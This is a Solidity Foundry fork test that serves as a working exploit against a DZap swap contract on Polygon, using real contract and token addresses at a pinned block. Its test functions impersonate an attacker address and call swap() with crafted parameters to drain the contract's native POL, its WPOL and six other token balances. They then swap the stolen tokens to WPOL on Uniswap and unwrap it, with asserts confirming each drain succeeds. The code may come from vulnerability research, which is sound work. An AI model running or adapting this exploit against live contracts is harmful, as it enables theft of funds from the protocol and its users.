// SPDX-License-Identifier: MIT
pragma solidity 0.8.27;
import "forge-std/Test.sol";
import "forge-std/console2.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IWPOL is IERC20 { function withdraw(uint256) external; }

interface IDZap {
    struct InputToken { address token; uint256 amount; bytes permit; }
    struct SwapData { address recipient; address from; address to; uint256 fromAmount; uint256 minToAmount; }
    struct SwapExecutionData { string dex; address callTo; address approveTo; bytes swapCallData; bool isDirectTransfer; }
    function swap(bytes32, address, InputToken[] calldata, SwapData[] calldata, SwapExecutionData[] calldata, bool) external payable;
}

interface ISwapRouter02 {
    struct ExactInputSingleParams {
        address tokenIn; address tokenOut; uint24 fee; address recipient;
        uint256 amountIn; uint256 amountOutMinimum; uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}

contract DzapForkTest is Test {
    address constant D = 0xF708e11A7C94abdE8f6217B13e6fE39C8b9cC0a6;
    address constant ROUTER = 0x68b3465833fb72A70ecDF485E0e4C7bD8665Fc45;
    address constant EEE = 0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE;
    address constant WPOL = 0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270;
    address constant ATT = address(0x000000000000000000000000000000000000a11c);
    uint256 constant PIN = 99624393;

    function setUp() public {
        vm.createSelectFork("polygon", PIN);
    }

    function _drainNative() internal {
        uint256 amt = D.balance;
        IDZap.InputToken[] memory ins = new IDZap.InputToken[](0);
        IDZap.SwapData[] memory sd = new IDZap.SwapData[](1);
        sd[0] = IDZap.SwapData(ATT, EEE, EEE, amt, 0);
        IDZap.SwapExecutionData[] memory ex = new IDZap.SwapExecutionData[](1);
        ex[0] = IDZap.SwapExecutionData("uniswap", ROUTER, ROUTER, hex"deadbeef", false);
        uint256 ab = ATT.balance;
        vm.prank(ATT);
        IDZap(D).swap(bytes32(uint256(1)), ATT, ins, sd, ex, true);
        console2.log("attacker before", ab);
        console2.log("attacker after", ATT.balance);
        console2.log("expected amt", amt);
        require(ATT.balance - ab == amt, "native drain mismatch");
        require(D.balance == 0, "diamond still has native");
    }

    function _drainToken(address tok, uint256 amt) internal {
        uint256 tb = IERC20(tok).balanceOf(ATT);
        IDZap.InputToken[] memory ins = new IDZap.InputToken[](0);
        IDZap.SwapData[] memory sd = new IDZap.SwapData[](1);
        sd[0] = IDZap.SwapData(ATT, tok, EEE, amt, 0);
        IDZap.SwapExecutionData[] memory ex = new IDZap.SwapExecutionData[](1);
        ex[0] = IDZap.SwapExecutionData("uniswap", ROUTER, ROUTER, hex"deadbeef", false);
        vm.prank(ATT);
        IDZap(D).swap(bytes32(uint256(1)), ATT, ins, sd, ex, true);
        require(IERC20(tok).balanceOf(ATT) - tb == amt, "token drain mismatch");
    }

    function test_DZap_NativeAndWPOL() public {
        uint256 nat = D.balance;
        console2.log("diamond native before", nat);
        _drainNative();
        console2.log("attacker native after", ATT.balance);
        uint256 wpolBal = IERC20(WPOL).balanceOf(D);
        console2.log("diamond WPOL raw", wpolBal);
        _drainToken(WPOL, wpolBal);
        console2.log("attacker WPOL raw", IERC20(WPOL).balanceOf(ATT));
        require(D.balance == 0, "native not drained");
        require(IERC20(WPOL).balanceOf(D) == 0, "wpol not drained");
    }

    function test_DZap_ExitSamples() public {
        address[6] memory toks = [
            0xEB7aC98e4FfF85FaBA8EcAa10d0DED182b3294af, // SANTA fee 3000
            0xfB106B267d23A037893509E361275DCea6f55266, // EVAA fee 3000
            0xC7151B6888dd6EdD2e99af41b50A8a7090FF3B18, // GM fee 3000
            0xeec2e6F8bBe410Ec8Bc9F557A4930Ccc9aed1DE7, // AI fee 3000
            0x3504C1Bb5D78aC46C2FeFD3F70703a57c0D14Bc0, // BEAT fee 3000
            0x1Dd051CDb0e60e28ddc47EA2278285E43F4Df681  // GENESIS fee 3000
        ];
        string[6] memory syms = ["SANTA","EVAA","GM","AI","BEAT","GENESIS"];
        uint256 totalWpol = 0;
        for (uint i = 0; i < toks.length; i++) {
            uint256 bal = IERC20(toks[i]).balanceOf(D);
            _drainToken(toks[i], bal);
            vm.startPrank(ATT);
            IERC20(toks[i]).approve(ROUTER, type(uint256).max);
            try ISwapRouter02(ROUTER).exactInputSingle(
                ISwapRouter02.ExactInputSingleParams(toks[i], WPOL, 3000, ATT, bal, 0, 0)
            ) returns (uint256 out) {
                totalWpol += out;
                console2.log(syms[i]); console2.log("  sold raw", bal); console2.log("  WPOL out", out);
            } catch {
                console2.log(syms[i], "SWAP FAILED");
            }
            vm.stopPrank();
        }
        console2.log("total WPOL from 6 sample exits", totalWpol);
        // unwrap WPOL to native POL
        uint256 wp = IERC20(WPOL).balanceOf(ATT);
        vm.prank(ATT);
        IWPOL(WPOL).withdraw(wp);
        console2.log("attacker native after unwrap", ATT.balance);
    }
}
